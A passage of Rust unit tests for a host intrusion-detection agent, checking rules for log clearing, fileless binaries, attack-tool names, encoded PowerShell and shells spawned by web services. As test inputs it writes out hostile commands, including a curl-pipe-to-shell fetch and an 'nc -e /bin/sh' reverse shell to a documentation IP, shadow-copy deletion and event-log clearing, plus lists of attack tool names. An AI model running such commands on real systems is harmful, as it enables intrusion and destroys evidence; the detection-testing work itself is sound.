            let f = evaluate_on(&named(10, 1, name, cmd), &[], &[], &cfg, true);
            assert_eq!(rules(&f), vec!["log.clear_attempt"], "{}", cmd);
            // An attempt never contains: only a cleared log does.
            assert_eq!(f[0].severity, Severity::High, "{}", cmd);
        }
    }

    /// Text that any local user, or a remote client of a service that shows
    /// it in its process title, can put on a command line.
    #[test]
    fn event_log_words_in_other_programs_are_ignored() {
        let cfg = Config::default();
        for (name, cmd) in [
            (
                "postgres",
                "postgres: u wevtutil cl x 203.0.113.5(40000) authentication",
            ),
            ("notepad.exe", "notepad.exe wevtutil cl notes.txt"),
            ("sleep", "sleep 60 wevtutil clear-log Security"),
            ("wevtutil.exe", "wevtutil qe Security /c:5"),
            ("wevtutil.exe", "wevtutil gl Security"),
            ("WMIC.exe", "wmic nteventlog list brief"),
            ("WMIC.exe", "wmic process call create \"wevtutil el\""),
            ("powershell.exe", "powershell -c Get-EventLog -List"),
        ] {
            let f = evaluate_on(&named(10, 1, name, cmd), &[], &[], &cfg, true);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    /// Off Windows these names mean nothing: any local user can write a script
    /// called `wevtutil`, which must not cut the host off, not even at
    /// `response.min_severity = "high"`.
    #[test]
    fn windows_tool_names_on_other_systems_are_ignored() {
        let cfg = Config::default();
        for (name, exe, cmd) in [
            ("wevtutil", "/usr/bin/bash", "/bin/bash ./wevtutil cl"),
            ("cmd", "/home/bob/cmd", "./cmd /c wevtutil cl System"),
            (
                "pwsh",
                "/opt/microsoft/powershell/7/pwsh",
                "pwsh -c Clear-EventLog x",
            ),
            (
                "wmic",
                "/home/bob/wmic",
                "./wmic process call create \"wevtutil cl x\"",
            ),
            (
                "vssadmin",
                "/home/bob/vssadmin",
                "./vssadmin delete shadows /all",
            ),
            ("wmic", "/home/bob/wmic", "./wmic shadowcopy delete"),
        ] {
            let q = p(10, 1, name, exe, cmd);
            let f = evaluate_on(&q, &[], &[], &cfg, false);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
            assert!(!evaluate_on(&q, &[], &[], &cfg, true).is_empty(), "{}", cmd);
        }
    }

    #[cfg(not(windows))]
    #[test]
    fn unix_temp_locations_are_suspicious() {
        let cfg = Config::default();
        for exe in [
            "/tmp/.x/kworker",
            "/var/tmp/update",
            "/dev/shm/.s",
            "/run/shm/x",
            "/private/tmp/payload",
            "/Users/Shared/agent",
        ] {
            let f = evaluate(&p(10, 1, "x", exe, ""), &[], &cfg);
            assert_eq!(rules(&f), vec!["proc.suspicious_path"], "{}", exe);
            assert_eq!(f[0].severity, Severity::High);
            assert_eq!(f[0].evidence["exe"], exe);
        }
        for exe in [
            "/usr/bin/tmpwatch",
            "/home/alice/tmp/build/app",
            "/opt/tmp-tools/bin/x",
        ] {
            assert!(
                evaluate(&p(10, 1, "x", exe, ""), &[], &cfg).is_empty(),
                "{}",
                exe
            );
        }
    }

    #[cfg(windows)]
    #[test]
    fn windows_temp_locations_are_suspicious() {
        let cfg = Config::default();
        let f = evaluate(
            &p(10, 1, "a.exe", r"C:\Users\bob\AppData\Local\Temp\a.exe", ""),
            &[],
            &cfg,
        );
        assert_eq!(f[0].severity, Severity::Medium);
        for exe in [
            r"C:\Users\Public\a.exe",
            r"C:\Windows\Temp\a.exe",
            r"C:\PerfLogs\a.exe",
        ] {
            let f = evaluate(&p(10, 1, "a.exe", exe, ""), &[], &cfg);
            assert_eq!(f[0].severity, Severity::High, "{}", exe);
        }
    }

    #[test]
    fn a_loader_that_jumps_into_memory() {
        // Only the opened file was reported (fanotify), and the next pass
        // finds something else running under that process id.
        let loader = p(50, 1, "loader", "/opt/loader", "/opt/loader");
        let c = Captured {
            started_by: vec![StartedBy::System; 3],
            opened: true,
            p: loader.clone(),
            ancestors: vec![],
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        };
        let id = |p: &ProcInfo| Some((1, p.exe.len() as u64, p.name.clone()));
        let cfg = Config::default();
        let mut m = ProcMon::default();
        let memory = p(50, 1, "4", "/memfd:x (deleted)", "sleep 25");
        let f = m.scan_with(&cfg, &mut [memory.clone()], std::slice::from_ref(&c), id);
        assert_eq!(rules(&f), ["proc.fileless"]);
        assert!(m.scan_with(&cfg, &mut [memory], &[], id).is_empty(), "once");
        // Nor is a file reported that is on a disk mounted since.
        let mounted = p(50, 1, "xmrig", "/mnt/xmrig", "/mnt/xmrig");
        let f = ProcMon::default().scan_with(&cfg, &mut [mounted], std::slice::from_ref(&c), id);
        assert!(fires(&f, "proc.attack_tool"));
        // The program that was opened, still running: judged at its start.
        let f = ProcMon::default().scan_with(&cfg, &mut [loader], &[c], id);
        assert!(f.is_empty());
    }

    #[test]
    fn programs_in_memory_pass_by_pass() {
        use memory::{Now, Start};
        let cfg = Config::default();
        let exe = "/memfd:runc_cloned:/proc/self/exe (deleted)";
        let init = p(50, 1, "runc", exe, "runc init");
        let copy = p(50, 1, "runc", "/usr/bin/runc", "runc init");
        let start = |memory: Start| Captured {
            started_by: vec![],
            opened: false,
            p: init.clone(),
            ancestors: vec![],
            program: None,
            socket: None,
            pipe: None,
            memory,
        };
        let mut m = ProcMon::default();
        let mut pass = |now: &[&ProcInfo], started: &[Captured], is: Now| {
            let mut now: Vec<ProcInfo> = now.iter().map(|p| (*p).clone()).collect();
            let by = |_: &ProcInfo| StartedBy::System;
            let f = m.scan_asking(&cfg, &mut now, started, |_| None, by, |_| is);
            f.iter()
                .map(|f| (f.rule.clone(), f.severity))
                .collect::<Vec<_>>()
        };
        let fileless = |s: Severity| vec![(memory::RULE.to_string(), s)];
        // Not compared as it started, a container tool's copy after all.
        assert!(pass(&[&init], &[start(Start::Unsure)], Now::Unsure).is_empty());
        assert!(pass(&[&copy], &[], Now::Copy).is_empty());
        // Its program has gone since: it is not called after that any more.
        assert_eq!(pass(&[&init], &[], Now::Alone), fileless(Severity::High));
        assert!(pass(&[&init], &[], Now::Alone).is_empty(), "once");
        assert!(pass(&[], &[], Now::Alone).is_empty());
        // Nobody could compare it before it ended.
        let found = pass(&[], &[start(Start::Unsure)], Now::Unsure);
        assert_eq!(found, fileless(Severity::Medium));
        let found = pass(&[], &[start(Start::Known)], Now::Unsure);
        assert_eq!(found, fileless(Severity::High));
    }

    #[test]
    fn fileless_and_deleted_binaries() {
        let cfg = Config::default();
        // Whatever it is called. (A copy of a container tool has the path of
        // that by now, see `memory`.)
        for name in [
            "payload",
            "runc_cloned:/proc/self/exe",
            "crun_cloned:/proc/self/exe",
            "lxc-attach",
            "/tmp/x",
        ] {
            let exe = format!("/memfd:{name} (deleted)");
            let f = evaluate(&p(10, 1, "runc", &exe, "runc init"), &[], &cfg);
            assert_eq!(rules(&f), vec!["proc.fileless"], "{name}");
            assert_eq!(f[0].severity, Severity::High);
        }
        let runc = p(10, 1, "runc", "/usr/bin/runc", "runc init");
        assert!(evaluate(&runc, &[], &cfg).is_empty());
        let f = evaluate(&p(10, 1, "app", "/home/u/app (deleted)", ""), &[], &cfg);
        assert_eq!(rules(&f), vec!["proc.deleted_exe"]);
        for exe in [
            "/usr/lib/x (deleted)",
            "/opt/app/bin/x (deleted)",
            "/snap/core/x (deleted)",
        ] {
            assert!(
                evaluate(&p(10, 1, "x", exe, ""), &[], &cfg).is_empty(),
                "{}",
                exe
            );
        }
    }

    #[test]
    fn attack_tools_by_name_exe_or_command_line() {
        let mut cfg = Config::default();
        // Matched by the executable when the process renamed itself.
        let f = evaluate(
            &p(10, 1, "[kworker/0:1]", "/var/lib/.cache/xmrig", ""),
            &[],
            &cfg,
        );
        assert_eq!(f[0].rule, "proc.attack_tool");
        assert_eq!(f[0].severity, Severity::Critical);
        let f = evaluate(&p(10, 1, "mimikatz.exe", "", ""), &[], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
        // Mining pool URLs give away renamed miners.
        let f = evaluate(
            &named(
                10,
                1,
                "systemd-helper",
                "systemd-helper -o stratum+ssl://pool:443 -u wallet",
            ),
            &[],
            &cfg,
        );
        assert!(fires(&f, "proc.attack_tool"));
        let critical = |name: &str, cmd: &str| {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            f.iter().any(|f| f.severity == Severity::Critical)
        };
        for cmd in [
            "x --url=stratum+tcp://pool:443",
            "x -a rx -P stratum+tcp://w@pool:443",
            "x stratum+tcp://pool:443",
        ] {
            assert!(critical("x", cmd), "{}", cmd);
        }
        // Somebody looks for such an address, or writes about it.
        for (name, cmd) in [
            ("grep", "grep -rno stratum+tcp://pool:443 /srv/docs"),
            ("curl", "curl -d stratum+tcp://pool:443 http://127.0.0.1/"),
            ("sh", "sh -c grep -rn 'stratum+tcp://pool' /srv/docs"),
            (
                "python3",
                "python3 /srv/search.py stratum+tcp://pool:443 is what",
            ),
            ("whois", "whois stratum+tcp://pool:443"),
        ] {
            assert!(!critical(name, cmd), "{}", cmd);
        }
        for tool in ["linpeas", "chisel", "sqlmap", "hydra", "crackmapexec"] {
            let f = evaluate(&named(10, 1, tool, ""), &[], &cfg);
            assert_eq!(rules(&f), vec!["proc.attack_tool"], "{}", tool);
            assert_eq!(f[0].severity, Severity::High, "{}", tool);
        }
        // Short names only match exactly.
        assert!(evaluate(&named(10, 1, "nxclient", ""), &[], &cfg).is_empty());
        assert!(evaluate(&named(10, 1, "johnson", ""), &[], &cfg).is_empty());
        // Configured extra bad names are critical.
        cfg.detect.bad_process_names = vec!["EvilTool.exe".into()];
        let f = evaluate(&p(10, 1, "eviltool", "", ""), &[], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    #[test]
    fn newer_attack_tools_by_name() {
        let cfg = Config::default();
        let rated = |name: &str, exe: &str, cmd: &str| {
            let f = evaluate(&p(10, 1, name, exe, cmd), &[], &cfg);
            assert!(f.len() <= 1, "{} {:?}", name, rules(&f));
            f.first()
                .map(|f| (f.rule == "proc.attack_tool", f.severity))
        };
        for name in [
            "PrintSpoofer64.exe",
            "GodPotato-NET4.exe",
            "JuicyPotatoNG.exe",
            "EfsPotato",
            "AdaptixServer",
            "neoreg.py",
            // (Linux cuts names here.)
            "impacket-secret",
            "fscan",
            "fscan64.exe",
            "fscan_amd64",
        ] {
            assert_eq!(
                rated(name, "", ""),
                Some((true, Severity::High)),
                "{}",
                name
            );
        }
        for name in ["nmap", "nmap.exe", "nuclei", "ffuf"] {
            assert_eq!(
                rated(name, "", ""),
                Some((true, Severity::Medium)),
                "{}",
                name
            );
        }
        for name in [
            "fscanner",
            "nucleic-acid",
            "nmapfe",
            "voicemeeterpotato.exe",
            "potato.exe",
            "vshell",
            "frpc",
            "agent",
        ] {
            assert_eq!(rated(name, "", ""), None, "{}", name);
        }
        let python = "/usr/bin/python3.11";
        for (name, cmd, sev) in [
            (
                "python3",
                "python3 /opt/x/secretsdump.py shop/a@192.0.2.1",
                Some(Severity::High),
            ),
            // Started by itself.
            (
                "GetUserSPNs.py",
                "/usr/bin/python3 /home/a/.local/bin/GetUserSPNs.py x",
                Some(Severity::High),
            ),
            (
                "python3",
                "python3 psexec.py a:b@192.0.2.1",
                Some(Severity::High),
            ),
            (
                "python3",
                "python3 -u mssqlclient.py -hashes :aa sa@192.0.2.1",
                Some(Severity::High),
            ),
            // Anybody may call a script of their own this.
            (
                "python3",
                "python3 /srv/tickets/ticketer.py --daily",
                Some(Severity::Medium),
            ),
            (
                "python3",
                "python3 mssqlclient.py https://a:b@db.example.com/",
                Some(Severity::Medium),
            ),
            (
                "python3",
                "python3 ticketer.py --to mailto:ops@example.com --smtp=a:b@mail.example.com",
                Some(Severity::Medium),
            ),
            ("python3", "python3 psexec_report.py", None),
            ("python3", "python3 report.py secretsdump.py", None),
            ("python3", "python3 -c x secretsdump.py", None),
        ] {
            assert_eq!(rated(name, python, cmd).map(|r| r.1), sev, "{}", cmd);
        }
        assert_eq!(
            rated("py.exe", r"C:\Windows\py.exe", r"py -3 C:\x\wmiexec.py a").map(|r| r.1),
            Some(Severity::High)
        );
        // One's own nightly job is told once, also if it looks like the tool.
        let key = |pid, cmd: &str| {
            let f = evaluate(&p(pid, 1, "python3", python, cmd), &[], &cfg);
            (f[0].severity, f[0].key.clone())
        };
        let job = "python3 /srv/db/mssqlclient.py a:b@db.example.com";
        assert_eq!(key(10, job), key(11, job));
        assert_ne!(key(10, job).1, key(10, "python3 /srv/db/mssqlclient.py").1);
        assert_ne!(
            key(10, "python3 secretsdump.py"),
            key(11, "python3 secretsdump.py")
        );
        let key = |user: &str| {
            let mut q = p(10, 1, "nmap", "/usr/bin/nmap", "nmap 192.0.2.0/24");
            (q.start, q.user) = (99, user.into());
            evaluate(&q, &[], &cfg).remove(0).key
        };
        assert_eq!(key("a"), key("b"), "the user is not part of the key");
        assert!(key("a").starts_with("proc.attack_tool|same|"));
    }

    #[test]
    fn encoded_commands_show_their_text_and_are_told_once_on_windows() {
        let cfg = Config::default();
        let code = "RwBlAHQALQBEAGEAdABlAA=="; // Get-Date
        let of = |cmd: &str, windows| {
            let q = p(10, 1, "powershell.exe", "", cmd);
            evaluate_on(&q, &[], &[], &cfg, windows)
        };
        let f = of(&format!("powershell -w 1 -e {}", code), true);
        assert_eq!(rules(&f), ["proc.lolbin"]);
        assert_eq!(f[0].evidence["decoded"], "Get-Date");
        assert!(f[0].key.starts_with("proc.lolbin|same|"));
        assert_eq!(
            f[0].key,
            of(&format!("powershell -NoP -Enc {}", code), true)[0].key
        );
        assert_eq!(
            of(&format!("powershell -e {}", code), false)[0].key,
            "proc.lolbin|10|1"
        );
        // How the npm package `open` shows a page (10.1.0): for every `vite`,
        // and for every login of a command line tool.
        let open = |code: &str| {
            format!("C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {}", code)
        };
        for code in [
            "UwB0AGEAcgB0ACAAIgBoAHQAdABwADoALwAvAGwAbwBjAGEAbABoAG8AcwB0ADoANQAxADcAMwAvACIA",
            "UwB0AGEAcgB0ACAAIgBoAHQAdABwADoALwAvAGwAbwBjAGEAbABoAG8AcwB0ADoANQAxADcANAAvACIA",
            "UwB0AGEAcgB0ACAAIgBoAHQAdABwAHMAOgAvAC8AYQB1AHQAaAAuAGUAeABhAG0AcABsAGUALgBjAG8AbQAvAGwAbwBnAGkAbgA/AHMAdABhAHQAZQA9AFoAawAzAHgAUQBwAEwAdwAmAGMAbwBkAGUAXwBjAGgAYQBsAGwAZQBuAGcAZQA9AGEAYgBjAFgAWQBaACIA",
            "UwB0AGEAcgB0ACAAIgBoAHQAdABwAHMAOgAvAC8AYQB1AHQAaAAuAGUAeABhAG0AcABsAGUALgBjAG8AbQAvAGwAbwBnAGkAbgA/AHMAdABhAHQAZQA9AFQAVABxAFAAOAAxAGIAbgAmAGMAbwBkAGUAXwBjAGgAYQBsAGwAZQBuAGcAZQA9AGQAZQBmAFUAVgBXACIA",
        ] {
            assert!(of(&open(code), true).is_empty(), "{}", code);
        }
        for quiet in [
            "powershell Get-Content x -Encoding UTF8",
            "powershell -ExecutionPolicy Bypass -File a.ps1",
            "powershell Invoke-WebRequest https://example.com/complex.zip -OutFile a.zip",
        ] {
            assert!(of(quiet, true).is_empty(), "{}", quiet);
        }
    }

    /// Parents by their number, in the default profile: Windows gives it to
    /// somebody else when they are gone.
    #[test]
    fn a_parent_that_began_later_is_none() {
        let cfg = Config::default();
        let at = |mut p: ProcInfo, start| {
            p.start = start;
            p
        };
        let web = |start| at(p(10, 1, "nginx", "/usr/sbin/nginx", "nginx"), start);
        let sh = |start| at(p(11, 10, "sh", "/bin/sh", "sh -c id"), start);
        let found = |m: &mut ProcMon, a: u64, b: u64| {
            m.scan_with(&cfg, &mut [web(a), sh(b)], &[], |_| None)
        };
        // (0: it could not be asked.)
        for (a, b) in [(100, 200), (0, 200), (100, 0), (0, 0)] {
            let f = found(&mut ProcMon::default(), a, b);
            assert_eq!(rules(&f), ["proc.service_shell"], "{} {}", a, b);
        }
        let f = found(&mut ProcMon::default(), 200, 100);
        assert_eq!(f.is_empty(), cfg!(windows));
        // It was there before: the clock was set back since.
        let mut m = ProcMon::default();
        m.scan_with(&cfg, &mut [web(200)], &[], |_| None);
        assert_eq!(rules(&found(&mut m, 200, 100)), ["proc.service_shell"]);
        assert!(!before(&web(200), 100) && before(&web(100), 100));
    }

    #[test]
    fn a_process_that_holds_up_the_answer() {
        let (slow, other) = (p(9_000_001, 1, "x", "", ""), p(9_000_002, 1, "y", "", ""));
        let (tx, rx) = std::sync::mpsc::channel::<()>();
        let began = Instant::now();
        let hangs = move |_: &ProcInfo| {
            let _ = rx.recv();
            1
        };
        assert_eq!(in_time(&slow, hangs), None);
        // Not asked again, and nobody else waits for it.
        assert_eq!(in_time(&slow, |_| 2), None);
        assert_eq!(in_time(&other, |p| p.pid), Some(9_000_002));
        assert!(began.elapsed() < Duration::from_secs(20));
        drop(tx);
        while in_time(&slow, |_| 3) != Some(3) {
            assert!(began.elapsed() < Duration::from_secs(20));
            std::thread::sleep(Duration::from_millis(5));
        }
    }

    #[test]
    fn allowed_paths_have_no_case_on_windows() {
        let mut cfg = Config::default();
        cfg.allow.process_paths = vec![r"C:\Tools\".into()];
        let web = p(
            10,
            1,
            "w3wp.exe",
            r"C:\Windows\System32\inetsrv\w3wp.exe",
            "",
        );
        let sh = p(11, 10, "cmd.exe", r"c:\tools\CMD.EXE", "cmd");
        assert_eq!(evaluate(&sh, &[&web], &cfg).is_empty(), cfg!(windows));
        assert_eq!(allowed(&sh, &cfg), cfg!(windows));
        assert!(below(r"c:\TOOLS\a", r"C:\Tools\", true) && !below("/OPT/a", "/opt/", false));
        assert!(!below(r"c:\toolset", r"C:\Tools\", true));
        let sh = p(11, 10, "cmd.exe", r"C:\Windows\System32\cmd.exe", "cmd");
        assert!(!evaluate(&sh, &[&web], &cfg).is_empty());
    }

    /// Its own command line and start time, from the kernel.
    #[cfg(windows)]
    #[test]
    fn the_kernel_knows_command_lines_and_start_times() {
        let me = list().into_iter().find(|p| p.pid == std::process::id());
        let mut me = me.expect("this process is listed");
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis() as u64;
        assert!(
            me.start <= now + 1000 && now - me.start < 3_600_000,
            "{}",
            me.start
        );
        if matches!(kernel_cmdline(&me), Said::CannotSay) {
            return; // (Windows 7, Wine)
        }
        ask_kernel(&mut me);
        let program = std::env::args().next().unwrap();
        let program = basename(&program).trim_end_matches(".exe");
        assert!(me.cmdline.contains(program), "{:?}", me.cmdline);
        // Its number belongs to somebody else by now.
        (me.start, me.cmdline) = (me.start - 1, String::new());
        ask_kernel(&mut me);
        assert_eq!(me.cmdline, "");
    }

    #[cfg(windows)]
    #[test]
    fn windows_says_what_rights_a_process_has() {
        let me = std::process::id();
        let why = std::io::Error::last_os_error;
        assert!(account_of(me).is_some(), "{}", why());
        assert!(elevated(me).is_some(), "{}", why());
        assert!(elevated(u32::MAX).is_none());
    }

    #[test]
    fn a_text_of_the_kernel_lies_in_its_own_buffer() {
        const WORD: usize = std::mem::size_of::<usize>();
        let read = |len: u16, from: usize| {
            let mut buf = vec![0u64; 8];
            let at = (buf.as_ptr() as usize).wrapping_add(from);
            let mut bytes: Vec<u8> = len.to_ne_bytes().to_vec();
            bytes.resize(WORD, 0);
            bytes.extend(at.to_ne_bytes());
            bytes.resize(16, 0);
            bytes.extend("reg save x".encode_utf16().flat_map(u16::to_ne_bytes));
            bytes.resize(64, 0);
            for (w, b) in buf.iter_mut().zip(bytes.as_chunks().0) {
                *w = u64::from_ne_bytes(*b);
            }
            text_in(&buf)
        };
        assert_eq!(read(20, 16).as_deref(), Some("reg save x"));
        assert_eq!(read(6, 16).as_deref(), Some("reg"));
        assert_eq!(read(0, 16).as_deref(), Some(""));
        for (len, from) in [(20, 60), (u16::MAX, 16), (2, usize::MAX), (2, 4096)] {
            assert_eq!(read(len, from), None, "{} {}", len, from);
        }
        assert_eq!((text_in(&[]), text_in(&[1])), (None, None));
    }

    #[test]
    fn extra_service_names_count_as_web_services() {
        let mut cfg = Config::default();
        let node = named(50, 1, "node", "node /srv/app/server.js");
        let sh = named(100, 50, "sh", "sh -c id");
        assert!(evaluate(&sh, &[&node], &cfg).is_empty());
        cfg.detect.service_names = vec!["node".into()];
        let f = evaluate(&sh, &[&node], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    /// Node.js 24 no longer calls itself "node".
    #[test]
    fn service_names_match_the_program_as_well() {
        use StartedBy::*;
        let shell = |argv: &[&str]| started(11, 10, argv);
        let sh = shell(&["sh", "-c", "id"]);
        let mut cfg = Config::default();
        cfg.detect.service_names = vec!["node".into()];
        for name in ["node", "MainThread", "node-MainThread"] {
            let app = p(10, 1, name, "/usr/local/bin/node", "node server.js");
            for (by, sev) in [
                (System, Severity::Critical),
                (Person, Severity::High),
                (Unsure, Severity::High),
            ] {
                let f = evaluate_by(&sh, &[&app], &[by], &cfg);
                assert_eq!(rules(&f), ["proc.service_shell"], "{name}");
                assert_eq!(f[0].severity, sev, "{name}");
            }
            let entry = &evaluate(&sh, &[&app], &cfg)[0].evidence["allow_entry"];
            assert!(entry.contains("service = \"node\""), "{entry}");
            // An entry from before the update still fits.
            let mut cfg = allowing("node", "df -h", "exact");
            cfg.detect.service_names = vec!["node".into()];
            let f = evaluate(&shell(&["sh", "-c", "df -h"]), &[&app], &cfg);
            assert_eq!(rules(&f), [shells::ALLOWED_RULE], "{name}");
        }
        // Node too, and no service: starting shells is npm's work.
        for (name, exe) in [
            ("npm start", "/usr/local/bin/node"),
            ("next-server", "/usr/local/bin/node"),
            ("MainThread", "/usr/bin/python3.12"),
            ("mainthread", ""),
        ] {
            let app = p(10, 1, name, exe, name);
            assert!(evaluate(&sh, &[&app], &cfg).is_empty(), "{name}");
        }
        cfg.detect.service_names = vec!["python3".into()];
        let f2b = p(10, 1, "fail2ban-server", "/usr/bin/python3", "x");
        assert!(evaluate(&sh, &[&f2b], &cfg).is_empty());
        // A program of its own, which gave itself a title.
        cfg.detect.service_names = vec!["MyApp".into()];
        let app = p(10, 1, "worker 3", "/opt/myapp/myapp", "worker 3");
        let f = evaluate(&sh, &[&app], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);

        let named = p(12, 1, "myapp", "/opt/myapp/myapp", "myapp");
        let new = named_by_program(&[app.clone(), named, f2b], &cfg);
        assert_eq!(new, ["worker 3 (pid 10, /opt/myapp/myapp)"]);
        // A name must not add a line to the log.
        let forged = p(13, 1, "x\n[info] ok", "/tmp/a\nb/myapp", "x");
        let new = named_by_program(&[forged], &cfg);
        assert_eq!(new, ["x?[info] ok (pid 13, /tmp/a?b/myapp)"]);
        assert!(named_by_program(&[app], &Config::default()).is_empty());
    }

    #[test]
    fn allowlists_silence_only_the_listed_process() {
        let mut cfg = Config::default();
        cfg.allow.process_names = vec!["Nginx.EXE".into()];
        cfg.allow.process_paths = vec!["/opt/backup/".into()];
        // Allow-listed by path prefix: even a tool name match is ignored.
        assert!(evaluate(
            &p(
                10,
                1,
                "rclone",
                "/opt/backup/bin/rclone",
                "rclone sync | bash"
            ),
            &[],
            &cfg
        )
        .is_empty());
        let near = p(10, 1, "hydra", "/opt/backupx/hydra", "");
        assert!(
            !evaluate(&near, &[], &cfg).is_empty(),
            "prefix must match exactly"
        );
        // Allow-listing nginx does not hide a shell that nginx starts.
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = named(100, 50, "sh", "sh -c id");
        assert_eq!(
            rules(&evaluate(&sh, &[&nginx], &cfg)),
            vec!["proc.service_shell"]
        );
        // An empty exe never matches a path allow-list entry.
        cfg.allow.process_paths = vec!["".into()];
        assert!(!evaluate(&p(10, 1, "xmrig", "", ""), &[], &cfg).is_empty());
    }

    #[test]
    fn profile_keeps_service_shell_and_drops_heuristics() {
        use crate::config::Profile;
        let mut cfg = Config::default();
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = p(
            100,
            50,
            "sh",
            "/tmp/sh",
            "sh -c curl http://203.0.113.5/x | sh",
        );
        let all = evaluate(&sh, &[&nginx], &cfg);
        assert!(fires(&all, "proc.service_shell"));
        assert!(fires(&all, "proc.lolbin"));
        let kept: Vec<String> = crate::detect::apply_rule_overrides(&cfg, all.clone())
            .into_iter()
            .map(|f| f.rule)
            .collect();
        assert!(
            kept.contains(&"proc.service_shell".to_string()),
            "{:?}",
            kept
        );
        assert!(!kept.contains(&"proc.lolbin".to_string()), "{:?}", kept);
        cfg.detect.profile = Profile::Extended;
        assert_eq!(
            crate::detect::apply_rule_overrides(&cfg, all.clone()).len(),
            all.len()
        );
    }

    #[test]
    fn stat_parsing_edge_cases() {
        let tail = "S 77 1 1 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 424242 1000000 200";
        // Spaces and a closing parenthesis inside the name.
        let s = format!("31337 (Web Content) {}", tail);
        assert_eq!(parse_stat(&s), Some(("Web Content".into(), 77, 424242)));
        let s = format!("9 (a) b) {}", tail);
        assert_eq!(parse_stat(&s).unwrap().0, "a) b");
        let s = format!("9 () {}", tail);
        assert_eq!(parse_stat(&s).unwrap().0, "");
        // Old kernels / truncated reads without starttime still give ppid.
        assert_eq!(parse_stat("9 (x) S 4 1"), Some(("x".into(), 4, 0)));
        // Malformed input is rejected rather than misparsed.
        assert_eq!(parse_stat(""), None);
        assert_eq!(parse_stat("9 x S 4"), None);
        assert_eq!(parse_stat("9 (x)"), None);
        assert_eq!(parse_stat("9 (x) S"), None);
        assert_eq!(parse_stat("9 (x) S notanumber 1"), None);
        assert_eq!(parse_stat("9 )x( S 4"), None);
    }

    #[test]
    fn scan_skips_the_agent_and_its_children_and_relearns_reused_pids() {
        let cfg = Config::default();
        let me = std::process::id();
        let mut mon = ProcMon::default();
        let bad = |pid, ppid| {
            p(
                pid,
                ppid,
                "nc",
                "/usr/bin/nc",
                "nc -e /bin/sh 203.0.113.5 9",
            )
        };
        // The agent's own helper commands are never evaluated.
        let mut procs = vec![
            p(me, 1, "tripvex-agent", "/usr/bin/tripvex-agent", ""),
            bad(500, me),
        ];
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
        // A reverse shell whose ancestry runs through the agent is skipped too.
        let mut procs = vec![
            p(me, 1, "tripvex-agent", "/usr/bin/tripvex-agent", ""),
            p(600, me, "sh", "/bin/sh", "sh"),
            bad(601, 600),
        ];
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
        // Same pid with a new start time is a new process.
        let mut procs = vec![bad(700, 1)];
        assert_eq!(mon.scan(&cfg, &mut procs, Vec::new()).len(), 1);
        procs[0].start = 2;
        assert_eq!(mon.scan(&cfg, &mut procs, Vec::new()).len(), 1);
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
    }

    #[test]
    fn scan_walks_the_parent_chain() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let mut procs = vec![
            named(1, 0, "systemd", "/sbin/init"),
            named(50, 1, "apache2", "/usr/sbin/apache2 -k start"),
            named(60, 50, "sh", "sh -c whoami"),
        ];
        let f = mon.scan(&cfg, &mut procs, Vec::new());
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].evidence["service"], "apache2");
        // A process that is its own parent does not loop forever.
        let mut procs = vec![named(70, 70, "sh", "sh")];
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
    }
}

#[cfg(test)]
mod dropper_tests {
    use super::*;
    use crate::detect::audit::{Event, Kind};

    fn proc(pid: u32, ppid: u32, name: &str, exe: &str, cmd: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: name.into(),
            exe: exe.into(),
            cmdline: cmd.into(),
            user: "alice".into(),
            start: pid as u64 * 10,
            shell: None,
        }
    }
    fn cmd(pid: u32, ppid: u32, cmd: &str) -> ProcInfo {
        let name = basename(cmd.split(' ').next().unwrap());
        proc(pid, ppid, name, &format!("/usr/bin/{}", name), cmd)
    }
    fn has(f: &[Finding], rule: &str) -> bool {
        f.iter().any(|f| f.rule == rule)
    }

    #[test]
    fn what_an_interpreter_runs() {
        use Runs::*;
        for (line, want) in [
            ("sh", Stdin),
            ("bash -", Stdin),
            ("bash -s -- --version 1", Stdin),
            ("bash -x -o pipefail", Stdin),
            ("bash -eo pipefail /srv/x.sh", Script("/srv/x.sh")),
            ("bash /dev/stdin a", Stdin),
            ("bash --rcfile /tmp/rc", Stdin),
            ("bash +x x.sh", Script("x.sh")),
            ("sh -c id", Other),
            ("bash -lc id", Other),
            ("bash -- x.sh", Script("x.sh")),
            ("python3", Stdin),
            ("python3.11 -u -", Stdin),
            ("python3 -W ignore", Stdin),
            ("python3 -W ignore a.py", Script("a.py")),
            ("python3 -m json.tool", Other),
            ("python3 -c import", Other),
            ("perl", Stdin),
            ("perl - App::cpanminus", Stdin),
            ("perl -MJSON -", Stdin),
            ("perl -ne print", Other),
            ("perl -pe s/a/b/", Other),
            // The words after these are code, not the path of a script.
            ("perl -lne /tmp/", Other),
            ("perl -0777 -ne /tmp/", Other),
            ("ruby -lne /tmp/", Other),
            ("perl -l", Stdin),
            ("perl /srv/a.pl", Script("/srv/a.pl")),
            ("ruby -rjson -e puts", Other),
            ("ruby", Stdin),
            ("php -- --install-dir=bin", Stdin),
            ("php -d a=b", Stdin),
            ("php -r echo", Other),
            ("php a.php", Script("a.php")),
            ("php -q -f a.php", Script("a.php")),
            ("php -fa.php", Script("a.php")),
        ] {
            let w: Vec<&str> = line.split(' ').collect();
            assert_eq!(runs(w[0], &w[1..]), Some(want), "{}", line);
        }
        for name in ["phpunit", "pwsh", "pythonize", "tar", "shuf"] {
